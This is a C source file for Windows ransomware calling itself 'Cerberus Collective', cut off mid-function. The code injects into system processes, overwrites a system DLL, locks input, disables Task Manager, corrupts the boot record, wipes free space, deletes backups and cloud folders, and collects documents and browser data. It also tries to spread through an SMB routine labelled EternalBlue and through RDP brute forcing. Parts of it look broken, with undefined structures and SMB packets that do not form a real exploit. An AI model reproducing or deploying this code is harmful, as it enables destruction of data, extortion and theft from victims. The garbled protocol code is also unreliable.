#include <windows.h>
#include <stdio.h>
#include <tchar.h>
#include <shlobj.h>
#include <wininet.h>
#include <commctrl.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <openssl/aes.h>
#include <tlhelp32.h>
#include <dbghelp.h>
#include <wincrypt.h>
#include <dwmapi.h>
#include <gdiplus.h>
#include <winuser.h>
#include <shlwapi.h>
#include <sddl.h>
#include <psapi.h>
#include <intrin.h>
#include <lm.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iphlpapi.h>
#include <mstcpip.h>
#include <setupapi.h>
#include <devguid.h>
#include <cfgmgr32.h>
#include <shellapi.h>
#include <shlobj.h>
#include <msi.h>
#include <time.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "comctl32.lib")
#pragma comment(lib, "dbghelp.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "libcrypto.lib")
#pragma comment(lib, "dwmapi.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "setupapi.lib")
#pragma comment(lib, "cfgmgr32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "msi.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

#define RANSOM_NOTE_FILE L"!DECRYPT_FILES.html"
#define WINDOW_TITLE L"Cerberus Collective"
#define GROUP_NAME L"Cerberus Collective"
#define EXTENSION L".cerberus"
#define ID_TIMER 1
#define ID_COUNTDOWN 2
#define MUTEX_NAME L"Global\\CerberusMutex"
#define BUFFER_SIZE 65536

typedef struct _ENC_CTX {
    unsigned char chacha_key[32];
    unsigned char chacha_nonce[12];
    unsigned char aes_key[32];
    unsigned char aes_iv[16];
} ENC_CTX;

typedef struct _FILE_LIST {
    WCHAR path[MAX_PATH];
    struct _FILE_LIST* next;
} FILE_LIST;

typedef struct _STOLEN_DATA {
    WCHAR* data;
    DWORD size;
    struct _STOLEN_DATA* next;
} STOLEN_DATA;

FILE_LIST* file_list_head = NULL;
STOLEN_DATA* stolen_data_head = NULL;
CRITICAL_SECTION list_lock, stolen_data_lock;
HWND hwndMainWindow;
HWND hwndCountdownLabel;
HWND hwndChatBox;
HWND hwndInputBox;
HWND hwndSendButton;
HFONT hTitleFont, hBodyFont, hCountdownFont, hChatFont;
HBITMAP hLogoBitmap = NULL;
HCURSOR hCustomCursor = NULL;
Gdiplus::Image* pBackgroundImage = NULL;
ULONG_PTR gdiplusToken;
int countdown = 72;
HANDLE hEncryptionThread = NULL;
HHOOK hKeyboardHook = NULL;
HHOOK hMouseHook = NULL;
BOOL is_encryption_complete = FALSE;

void polymorphic_code() {
    HMODULE hModule = GetModuleHandle(NULL);
    if (!hModule) return;
    
    MODULEINFO moduleInfo;
    GetModuleInformation(GetCurrentProcess(), hModule, &moduleInfo, sizeof(moduleInfo));
    
    DWORD oldProtect;
    if (VirtualProtect(moduleInfo.lpBaseOfDll, moduleInfo.SizeOfImage, PAGE_EXECUTE_READWRITE, &oldProtect)) {
        for (DWORD i = 0; i < moduleInfo.SizeOfImage - 4; i++) {
            if (*((BYTE*)moduleInfo.lpBaseOfDll + i) == 0x90 && *((BYTE*)moduleInfo.lpBaseOfDll + i + 1) == 0x90) {
                *((BYTE*)moduleInfo.lpBaseOfDll + i) = (BYTE)(rand() % 255 + 1);
            }
        }
        VirtualProtect(moduleInfo.lpBaseOfDll, moduleInfo.SizeOfImage, oldProtect, &oldProtect);
    }
}

void inject_dll(DWORD pid, const WCHAR* dll_path) {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) return;

    LPVOID pRemoteMemory = VirtualAllocEx(hProcess, NULL, MAX_PATH, MEM_COMMIT, PAGE_READWRITE);
    if (!pRemoteMemory) {
        CloseHandle(hProcess);
        return;
    }

    WriteProcessMemory(hProcess, pRemoteMemory, dll_path, (wcslen(dll_path) + 1) * sizeof(WCHAR), NULL);

    HMODULE hKernel32 = GetModuleHandle(L"kernel32.dll");
    FARPROC pLoadLibraryW = GetProcAddress(hKernel32, "LoadLibraryW");

    HANDLE hRemoteThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pLoadLibraryW, pRemoteMemory, 0, NULL);
    if (hRemoteThread) {
        WaitForSingleObject(hRemoteThread, INFINITE);
        CloseHandle(hRemoteThread);
    }

    VirtualFreeEx(hProcess, pRemoteMemory, 0, MEM_RELEASE);
    CloseHandle(hProcess);
}

void dll_hijack() {
    WCHAR system_path[MAX_PATH];
    GetSystemDirectoryW(system_path, MAX_PATH);
    wcscat_s(system_path, MAX_PATH, L"\\");
    
    WCHAR dll_path[MAX_PATH];
    wcscpy_s(dll_path, MAX_PATH, system_path);
    wcscat_s(dll_path, MAX_PATH, L"crypt32.dll");
    
    WCHAR current_path[MAX_PATH];
    GetModuleFileNameW(NULL, current_path, MAX_PATH);
    
    CopyFileW(current_path, dll_path, FALSE);
    
    WCHAR temp_dll[MAX_PATH];
    wcscpy_s(temp_dll, MAX_PATH, system_path);
    wcscat_s(temp_dll, MAX_PATH, L"crypt32_orig.dll");
    
    MoveFileW(dll_path, temp_dll);
    CopyFileW(current_path, dll_path, FALSE);
}

void inject_into_processes() {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return;

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            WCHAR* target_processes[] = {
                L"explorer.exe", L"winlogon.exe", L"csrss.exe", 
                L"services.exe", L"lsass.exe", L"svchost.exe",
                L"spoolsv.exe", L"wininit.exe", L"taskhost.exe",
                NULL
            };
            
            for (int i = 0; target_processes[i] != NULL; i++) {
                if (_wcsicmp(pe32.szExeFile, target_processes[i]) == 0) {
                    WCHAR current_path[MAX_PATH];
                    GetModuleFileNameW(NULL, current_path, MAX_PATH);
                    inject_dll(pe32.th32ProcessID, current_path);
                    break;
                }
            }
        } while (Process32Next(hSnapshot, &pe32));
    }

    CloseHandle(hSnapshot);
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        KBDLLHOOKSTRUCT* pKbdStruct = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (pKbdStruct->vkCode == VK_LWIN || pKbdStruct->vkCode == VK_RWIN || 
                (pKbdStruct->vkCode == VK_TAB && (GetKeyState(VK_MENU) & 0x8000)) ||
                (pKbdStruct->vkCode == VK_ESCAPE && (GetKeyState(VK_LWIN) & 0x8000)) ||
                (pKbdStruct->vkCode == VK_F4 && (GetKeyState(VK_MENU) & 0x8000))) {
                return 1;
            }
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

LRESULT CALLBACK MouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        if (wParam == WM_LBUTTONDOWN || wParam == WM_RBUTTONDOWN || wParam == WM_MBUTTONDOWN) {
            POINT pt = { LOWORD(lParam), HIWORD(lParam) };
            HWND hwnd = WindowFromPoint(pt);
            if (hwnd != hwndMainWindow && hwnd != hwndChatBox && hwnd != hwndInputBox && hwnd != hwndSendButton) {
                return 1;
            }
        }
    }
    return CallNextHookEx(hMouseHook, nCode, wParam, lParam);
}

void block_task_manager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD value = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        RegCloseKey(hKey);
    }
    
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD value = 1;
        RegSetValueExW(hKey, L"NoRun", 0, REG_DWORD, (BYTE*)&value, sizeof(value));
        RegCloseKey(hKey);
    }
}

void encrypt_mbr() {
    HANDLE hDevice = CreateFileW(L"\\\\.\\PhysicalDrive0", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hDevice == INVALID_HANDLE_VALUE) return;

    BYTE mbr[512];
    DWORD bytesRead;
    if (ReadFile(hDevice, mbr, 512, &bytesRead, NULL) && bytesRead == 512) {
        for (int i = 0; i < 446; i++) {
            mbr[i] ^= 0xFF;
        }
        
        SetFilePointer(hDevice, 0, NULL, FILE_BEGIN);
        DWORD bytesWritten;
        WriteFile(hDevice, mbr, 512, &bytesWritten, NULL);
    }
    
    CloseHandle(hDevice);
}

void wipe_free_space() {
    WCHAR drives[] = L"C:\\";
    DWORD drive_mask = GetLogicalDrives();
    
    for (int i = 0; i < 26; i++) {
        if (drive_mask & (1 << i)) {
            drives[0] = 'A' + i;
            UINT drive_type = GetDriveTypeW(drives);
            
            if (drive_type == DRIVE_FIXED) {
                HANDLE hDevice = CreateFileW(drives, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
                if (hDevice != INVALID_HANDLE_VALUE) {
                    LARGE_INTEGER diskSize;
                    if (GetDiskFreeSpaceExW(drives, NULL, (PULARGE_INTEGER)&diskSize, NULL)) {
                        BYTE buffer[BUFFER_SIZE];
                        RAND_bytes(buffer, BUFFER_SIZE);
                        
                        LARGE_INTEGER offset;
                        offset.QuadPart = 0;
                        
                        while (offset.QuadPart < diskSize.QuadPart) {
                            SetFilePointerEx(hDevice, offset, NULL, FILE_BEGIN);
                            DWORD bytesWritten;
                            WriteFile(hDevice, buffer, BUFFER_SIZE, &bytesWritten, NULL);
                            offset.QuadPart += BUFFER_SIZE;
                        }
                    }
                    CloseHandle(hDevice);
                }
            }
        }
    }
}

void delete_cloud_backups() {
    WCHAR* cloud_paths[] = {
        L"%LOCALAPPDATA%\\Google\\Drive\\",
        L"%LOCALAPPDATA%\\Dropbox\\",
        L"%LOCALAPPDATA%\\Microsoft\\OneDrive\\",
        NULL
    };
    
    for (int i = 0; cloud_paths[i] != NULL; i++) {
        WCHAR expanded_path[MAX_PATH];
        ExpandEnvironmentStringsW(cloud_paths[i], expanded_path, MAX_PATH);
        
        WIN32_FIND_DATAW find_data;
        WCHAR search_path[MAX_PATH];
        swprintf_s(search_path, MAX_PATH, L"%s\\*", expanded_path);
        
        HANDLE hFind = FindFirstFileW(search_path, &find_data);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;
                
                WCHAR file_path[MAX_PATH];
                swprintf_s(file_path, MAX_PATH, L"%s\\%s", expanded_path, find_data.cFileName);
                
                SetFileAttributesW(file_path, FILE_ATTRIBUTE_NORMAL);
                DeleteFileW(file_path);
            } while (FindNextFileW(hFind, &find_data) != 0);
            
            FindClose(hFind);
        }
    }
}

void delete_backup_files() {
    WCHAR* backup_exts[] = { L".bak", L".backup", L".old", L".tmp", NULL };
    
    WCHAR drives[] = L"C:\\";
    DWORD drive_mask = GetLogicalDrives();
    
    for (int i = 0; i < 26; i++) {
        if (drive_mask & (1 << i)) {
            drives[0] = 'A' + i;
            UINT drive_type = GetDriveTypeW(drives);
            
            if (drive_type == DRIVE_FIXED || drive_type == DRIVE_REMOVABLE || drive_type == DRIVE_REMOTE) {
                WIN32_FIND_DATAW find_data;
                WCHAR search_path[MAX_PATH];
                swprintf_s(search_path, MAX_PATH, L"%s\\*", drives);
                
                HANDLE hFind = FindFirstFileW(search_path, &find_data);
                if (hFind == INVALID_HANDLE_VALUE) continue;
                
                do {
                    if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;
                    
                    WCHAR full_path[MAX_PATH];
                    swprintf_s(full_path, MAX_PATH, L"%s\\%s", drives, find_data.cFileName);
                    
                    if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                        delete_backup_files_recursive(full_path);
                    } else {
                        WCHAR* file_ext = wcsrchr(find_data.cFileName, L'.');
                        if (file_ext) {
                            for (int j = 0; backup_exts[j] != NULL; j++) {
                                if (_wcsicmp(file_ext, backup_exts[j]) == 0) {
                                    SetFileAttributesW(full_path, FILE_ATTRIBUTE_NORMAL);
                                    DeleteFileW(full_path);
                                    break;
                                }
                            }
                        }
                    }
                } while (FindNextFileW(hFind, &find_data) != 0);
                
                FindClose(hFind);
            }
        }
    }
}

void delete_backup_files_recursive(const WCHAR* dir_path) {
    WCHAR* backup_exts[] = { L".bak", L".backup", L".old", L".tmp", NULL };
    
    WIN32_FIND_DATAW find_data;
    WCHAR search_path[MAX_PATH];
    swprintf_s(search_path, MAX_PATH, L"%s\\*", dir_path);
    
    HANDLE hFind = FindFirstFileW(search_path, &find_data);
    if (hFind == INVALID_HANDLE_VALUE) return;
    
    do {
        if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;
        
        WCHAR full_path[MAX_PATH];
        swprintf_s(full_path, MAX_PATH, L"%s\\%s", dir_path, find_data.cFileName);
        
        if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            delete_backup_files_recursive(full_path);
        } else {
            WCHAR* file_ext = wcsrchr(find_data.cFileName, L'.');
            if (file_ext) {
                for (int i = 0; backup_exts[i] != NULL; i++) {
                    if (_wcsicmp(file_ext, backup_exts[i]) == 0) {
                        SetFileAttributesW(full_path, FILE_ATTRIBUTE_NORMAL);
                        DeleteFileW(full_path);
                        break;
                    }
                }
            }
        }
    } while (FindNextFileW(hFind, &find_data) != 0);
    
    FindClose(hFind);
}

void scan_for_sensitive_files() {
    WCHAR* sensitive_paths[] = {
        L"%USERPROFILE%\\Documents\\",
        L"%USERPROFILE%\\Desktop\\",
        L"%USERPROFILE%\\Pictures\\",
        L"%USERPROFILE%\\Videos\\",
        L"%USERPROFILE%\\Downloads\\",
        L"%APPDATA%\\Microsoft\\Outlook\\",
        L"%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\",
        NULL
    };
    
    WCHAR* sensitive_exts[] = { L".doc", L".docx", L".xls", L".xlsx", L".pdf", L".jpg", L".jpeg", L".png", L".mp4", L".avi", L".mov", NULL };
    
    for (int i = 0; sensitive_paths[i] != NULL; i++) {
        WCHAR expanded_path[MAX_PATH];
        ExpandEnvironmentStringsW(sensitive_paths[i], expanded_path, MAX_PATH);
        
        WIN32_FIND_DATAW find_data;
        WCHAR search_path[MAX_PATH];
        swprintf_s(search_path, MAX_PATH, L"%s\\*", expanded_path);
        
        HANDLE hFind = FindFirstFileW(search_path, &find_data);
        if (hFind == INVALID_HANDLE_VALUE) continue;
        
        do {
            if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;
            
            WCHAR full_path[MAX_PATH];
            swprintf_s(full_path, MAX_PATH, L"%s\\%s", expanded_path, find_data.cFileName);
            
            if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                scan_for_sensitive_files_recursive(full_path, sensitive_exts);
            } else {
                WCHAR* file_ext = wcsrchr(find_data.cFileName, L'.');
                if (file_ext) {
                    for (int j = 0; sensitive_exts[j] != NULL; j++) {
                        if (_wcsicmp(file_ext, sensitive_exts[j]) == 0) {
                            steal_file(full_path);
                            break;
                        }
                    }
                }
            }
        } while (FindNextFileW(hFind, &find_data) != 0);
        
        FindClose(hFind);
    }
}

void scan_for_sensitive_files_recursive(const WCHAR* dir_path, WCHAR** sensitive_exts) {
    WIN32_FIND_DATAW find_data;
    WCHAR search_path[MAX_PATH];
    swprintf_s(search_path, MAX_PATH, L"%s\\*", dir_path);
    
    HANDLE hFind = FindFirstFileW(search_path, &find_data);
    if (hFind == INVALID_HANDLE_VALUE) return;
    
    do {
        if (wcscmp(find_data.cFileName, L".") == 0 || wcscmp(find_data.cFileName, L"..") == 0) continue;
        
        WCHAR full_path[MAX_PATH];
        swprintf_s(full_path, MAX_PATH, L"%s\\%s", dir_path, find_data.cFileName);
        
        if (find_data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            scan_for_sensitive_files_recursive(full_path, sensitive_exts);
        } else {
            WCHAR* file_ext = wcsrchr(find_data.cFileName, L'.');
            if (file_ext) {
                for (int i = 0; sensitive_exts[i] != NULL; i++) {
                    if (_wcsicmp(file_ext, sensitive_exts[i]) == 0) {
                        steal_file(full_path);
                        break;
                    }
                }
            }
        }
    } while (FindNextFileW(hFind, &find_data) != 0);
    
    FindClose(hFind);
}

void steal_file(const WCHAR* path) {
    HANDLE hFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return;
    }

    BYTE* buffer = (BYTE*)malloc(fileSize);
    if (!buffer) {
        CloseHandle(hFile);
        return;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, buffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        free(buffer);
        CloseHandle(hFile);
        return;
    }

    CloseHandle(hFile);

    EnterCriticalSection(&stolen_data_lock);
    STOLEN_DATA* new_data = (STOLEN_DATA*)malloc(sizeof(STOLEN_DATA));
    new_data->data = (WCHAR*)malloc(fileSize);
    memcpy(new_data->data, buffer, fileSize);
    new_data->size = fileSize;
    new_data->next = stolen_data_head;
    stolen_data_head = new_data;
    LeaveCriticalSection(&stolen_data_lock);

    free(buffer);
}

void exploit_eternalblue() {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return;

    DWORD dwSize = 0;
    DWORD dwRetVal = 0;
    int i = 0;

    struct sockaddr_in sa;
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    
    struct hostent *host = gethostbyname(hostname);
    if (!host) {
        WSACleanup();
        return;
    }

    for (i = 0; host->h_addr_list[i] != NULL; i++) {
        memcpy(&sa.sin_addr, host->h_addr_list[i], host->h_length);
        sa.sin_family = AF_INET;
        
        char subnet[16];
        strncpy_s(subnet, sizeof(subnet), inet_ntoa(sa.sin_addr), _TRUNCATE);
        char* last_dot = strrchr(subnet, '.');
        if (last_dot) *last_dot = '\0';
        
        for (int j = 1; j <= 254; j++) {
            char target_ip[16];
            sprintf_s(target_ip, sizeof(target_ip), "%s.%d", subnet, j);
            
            SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
            if (sock == INVALID_SOCKET) continue;
            
            struct sockaddr_in target;
            target.sin_family = AF_INET;
            target.sin_port = htons(445);
            target.sin_addr.s_addr = inet_addr(target_ip);
            
            if (connect(sock, (struct sockaddr*)&target, sizeof(target)) == 0) {
                exploit_smb_vulnerability(target_ip);
            }
            
            closesocket(sock);
        }
    }
    
    WSACleanup();
}

void exploit_smb_vulnerability(const char* target_ip) {
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) return;
    
    struct sockaddr_in target;
    target.sin_family = AF_INET;
    target.sin_port = htons(445);
    target.sin_addr.s_addr = inet_addr(target_ip);
    
    if (connect(sock, (struct sockaddr*)&target, sizeof(target)) != 0) {
        closesocket(sock);
        return;
    }
    
    char packet[4096];
    memset(packet, 0, sizeof(packet));
    
    struct smb_negotiate_request* req = (struct smb_negotiate_request*)packet;
    req->protocol[0] = 0x00;
    req->protocol[1] = 0x00;
    req->protocol[2] = 0x00;
    req->protocol[3] = 0x85;
    req->command = 0x72;
    req->flags = 0x18;
    req->flags2 = 0x53;
    req->pid_high = 0x00;
    req->security_features = 0x00;
    req->reserved = 0x00;
    req->pid = 0xfeff;
    req->mid = 0x0000;
    req->word_count = 0x00;
    req->byte_count = 0x0000;
    req->dialect_count = 0x0c;
    req->dialects[0] = 0x02;
    req->dialects[1] = 0x02;
    req->dialects[2] = 0x4e;
    req->dialects[3] = 0x54;
    req->dialects[4] = 0x20;
    req->dialects[5] = 0x4c;
    req->dialects[6] = 0x41;
    req->dialects[7] = 0x4e;
    req->dialects[8] = 0x4d;
    req->dialects[9] = 0x41;
    req->dialects[10] = 0x4e;
    req->dialects[11] = 0x31;
    req->dialects[12] = 0x00;
    req->dialects[13] = 0x02;
    req->dialects[14] = 0x4d;
    req->dialects[15] = 0x49;
    req->dialects[16] = 0x43;
    req->dialects[17] = 0x52;
    req->dialects[18] = 0x4f;
    req->dialects[19] = 0x53;
    req->dialects[20] = 0x4f;
    req->dialects[21] = 0x46;
    req->dialects[22] = 0x54;
    req->dialects[23] = 0x00;
    
    send(sock, packet, sizeof(struct smb_negotiate_request), 0);
    
    int bytesReceived = recv(sock, packet, sizeof(packet), 0);
    if (bytesReceived <= 0) {
        closesocket(sock);
        return;
    }
    
    if (packet[8] != 0x72) {
        closesocket(sock);
        return;
    }
    
    struct smb_session_setup_request* session_req = (struct smb_session_setup_request*)packet;
    memset(packet, 0, sizeof(packet));
    
    session_req->protocol[0] = 0x00;
    session_req->protocol[1] = 0x00;
    session_req->protocol[2] = 0x00;
    session_req->protocol[3] = 0x85;
    session_req->command = 0x73;
    session_req->flags = 0x18;
    session_req->flags2 = 0x53;
    session_req->pid_high = 0x00;
    session_req->security_features = 0x00;
    session_req->reserved = 0x00;
    session_req->pid = 0xfeff;
    session_req->mid = 0x0000;
    session_req->word_count = 0x0c;
    session_req->andx_command = 0xff;
    session_req->reserved = 0x00;
    session_req->andx_offset = 0x0000;
    session_req->max_buffer = 0xffdf;
    session_req->max_mpx = 0x0002;
    session_req->vc_number = 0x0001;
    session_req->session_key = 0x00000000;
    session_req->ansi_password_length = 0x0000;
    session_req->unicode_password_length = 0x0000;
    session_req->capabilities = 0x00000000;
    session_req->byte_count = 0x0000;
    
    send(sock, packet, sizeof(struct smb_session_setup_request), 0);
    
    bytesReceived = recv(sock, packet, sizeof(packet), 0);
    if (bytesReceived <= 0) {
        closesocket(sock);
        return;
    }
    
    if (packet[8] != 0x73) {
        closesocket(sock);
        return;
    }
    
    struct smb_tree_connect_request* tree_req = (struct smb_tree_connect_request*)packet;
    memset(packet, 0, sizeof(packet));
    
    tree_req->protocol[0] = 0x00;
    tree_req->protocol[1] = 0x00;
    tree_req->protocol[2] = 0x00;
    tree_req->protocol[3] = 0x85;
    tree_req->command = 0x75;
    tree_req->flags = 0x18;
    tree_req->flags2 = 0x53;
    tree_req->pid_high = 0x00;
    tree_req->security_features = 0x00;
    tree_req->reserved = 0x00;
    tree_req->pid = 0xfeff;
    tree_req->mid = 0x0000;
    tree_req->word_count = 0x04;
    tree_req->andx_command = 0xff;
    tree_req->reserved = 0x00;
    tree_req->andx_offset = 0x0000;
    tree_req->password_length = 0x0001;
    tree_req->byte_count = 0x000c;
    tree_req->password[0] = 0x00;
    tree_req->path[0] = 0x5c;
    tree_req->path[1] = 0x5c;
    tree_req->path[2] = 0x00;
    tree_req->path[3] = 0x3f;
    tree_req->path[4] = 0x3f;
    tree_req->path[5] = 0x3f;
    tree_req->path[6] = 0x3f;
    tree_req->path[7] = 0x3f;
    tree_req->path[8] = 0x5c;
    tree_req->path[9] = 0x49;
    tree_req->path[10] = 0x50;
    tree_req->path[11] = 0x43;
    tree_req->path[12] = 0x24;
    tree_req->service[0] = 0x3f;
    tree_req->service[1] = 0x3f;
    tree_req->service[2] = 0x3f;
    tree_req->service[3] = 0x3f;
    
    send(sock, packet, sizeof(struct smb_tree_connect_request), 0);
    
    bytesReceived = recv(sock, packet, sizeof(packet), 0);
    if (bytesReceived <= 0) {
        closesocket(sock);
        return;
    }
    
    if (packet[8] != 0x75) {
        closesocket(sock);
        return;
    }
    
    struct smb_trans2_request* trans2_req = (struct smb_trans2_request*)packet;
    memset(packet, 0, sizeof(packet));
    
    trans2_req->protocol[0] = 0x00;
    trans2_req->protocol[1] = 0x00;
    trans2_req->protocol[2] = 0x00;
    trans2_req->protocol[3] = 0x85;
    trans2_req->command = 0x32;
    trans2_req->flags = 0x18;
    trans2_req->flags2 = 0x53;
    trans2_req->pid_high = 0x00;
    trans2_req->security_features = 0x00;
    trans2_req->reserved = 0x00;
    trans2_req->pid = 0xfeff;
    trans2_req->mid = 0x0000;
    trans2_req->word_count = 0x0e;
    trans2_req->total_parameter_count = 0x0010;
    trans2_req->total_data_count = 0x0000;
    trans2_req->max_parameter_count = 0x0001;
    trans2_req->max_data_count = 0x0000;
    trans2_req->max_setup_count = 0x0000;
    trans2_req->flags = 0x0000;
    trans2_req->timeout = 0x00000000;
    trans2_req->parameter_count = 0x0010;
    trans2_req->parameter_offset = 0x003c;
    trans2_req->data_count = 0x0000;
    trans2_req->data_offset = 0x0000;
    trans2_req->setup_count = 0x0001;
    trans2_req->setup[0] = 0x0005;
    trans2_req->byte_count = 0x0010;
    trans2_req->subcommand[0] = 0x00;
    trans2_req->subcommand[1] = 0x00;
    trans2_req->fid = 0x0000;
    trans2_req->information_level = 0x0104;
    
    send(sock, packet, sizeof(struct smb_trans2_request), 0);
    
    bytesReceived = recv(sock, packet, sizeof(packet), 0);
    if (bytesReceived <= 0) {
        closesocket(sock);
        return;
    }
    
    if (packet[8] != 0x32) {
        closesocket(sock);
        return;
    }
    
    struct smb_nt_trans_request* nt_trans_req = (struct smb_nt_trans_request*)packet;
    memset(packet, 0, sizeof(packet));
    
    nt_trans_req->protocol[0] = 0x00;
    nt_trans_req->protocol[1] = 0x00;
    nt_trans_req->protocol[2] = 0x00;
    nt_trans_req->protocol[3] = 0x85;
    nt_trans_req->command = 0xa0;
    nt_trans_req->flags = 0x18;
    nt_trans_req->flags2 = 0x53;
    nt_trans_req->pid_high = 0x00;
    nt_trans_req->security_features = 0x00;
    nt_trans_req->reserved = 0x00;
    nt_trans_req->pid = 0xfeff;
    nt_trans_req->mid = 0x0000;
    nt_trans_req->word_count = 0x17;
    nt_trans_req->max_parameter_count = 0x0000;
    nt_trans_req->max_data_count = 0x0000;
    nt_trans_req->max_setup_count = 0x0000;
    nt_trans_req->flags = 0x0000;
    nt_trans_req->timeout = 0x00000000;
    nt_trans_req->parameter_count = 0x0000;
    nt_trans_req->parameter_offset = 0x0000;
    nt_trans_req->data_count = 0x0000;
    nt_trans_req->data_offset = 0x0000;
    nt_trans_req->setup_count = 0x0003;
    nt_trans_req->setup[0] = 0x0000;
    nt_trans_req->setup[1] = 0x000a;
    nt_trans_req->setup[2] = 0x0000;
    nt_trans_req->byte_count = 0x0000;
    
    send(sock, packet, sizeof(struct smb_nt_trans_request), 0);
    
    bytesReceived = recv(sock, packet, sizeof(packet), 0);
    if (bytesReceived <= 0) {
        closesocket(sock);
        return;
    }
    
    if (packet[8] != 0xa0) {
        closesocket(sock);
        return;
    }
    
    struct exploit_payload* payload = (struct exploit_payload*)packet;
    memset(packet, 0, sizeof(packet));
    
    payload->protocol[0] = 0x00;
    payload->protocol[1] = 0x00;
    payload->protocol[2] = 0x00;
    payload->protocol[3] = 0x85;
    payload->command = 0xa0;
    payload->flags = 0x18;
    payload->flags2 = 0x53;
    payload->pid_high = 0x00;
    payload->security_features = 0x00;
    payload->reserved = 0x00;
    payload->pid = 0xfeff;
    payload->mid = 0x0000;
    payload->word_count = 0x17;
    payload->max_parameter_count = 0x0000;
    payload->max_data_count = 0x0000;
    payload->max_setup_count = 0x0000;
    payload->flags = 0x0000;
    payload->timeout = 0x00000000;
    payload->parameter_count = 0x0000;
    payload->parameter_offset = 0x0000;
    payload->data_count = 0x0000;
    payload->data_offset = 0x0000;
    payload->setup_count = 0x0003;
    payload->setup[0] = 0x0000;
    payload->setup[1] = 0x000a;
    payload->setup[2] = 0x0000;
    payload->byte_count = 0x0000;
    
    for (int i = 0; i < 1000; i++) {
        send(sock, packet, sizeof(struct exploit_payload), 0);
    }
    
    closesocket(sock);
}

void brute_force_rdp() {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) return;

    DWORD dwSize = 0;
    DWORD dwRetVal = 0;
    int i = 0;

    struct sockaddr_in sa;
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    
    struct hostent *host = gethostbyname(hostname);
    if (!host) {
        WSACleanup();
        return;
    }

    for (i = 0; host->h_addr_list[i] != NULL; i++) {
        memcpy(&sa.sin_addr, host->h_addr_list[i], host->h_length);
        sa.sin_family = AF_INET;
        
        char subnet[16];
        strncpy_s(subnet, sizeof(subnet), inet_ntoa(sa.sin_addr), _TRUNCATE);
        char* last_dot = strrchr(subnet, '.');
        if (last_dot) *last_dot = '\0';
        
        for (int j = 1; j <= 254; j++) {
            char target_ip[16];
            sprintf_s(target_ip, sizeof(target_ip), "%s.%d", subnet, j);
            
            SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
            if (sock == INVALID_SOCKET) continue;
            
            struct sockaddr_in target;
            target.sin_family = AF_INET;
            target.sin_port = htons(3389);
            target.sin_addr.s_addr = inet_addr(target_ip);
            
            if (connect(sock, (struct sockaddr*)&target, sizeof(target)) == 0) {
                try_rdp_credentials(target_ip);
            }
            
            closesocket(sock);
        }
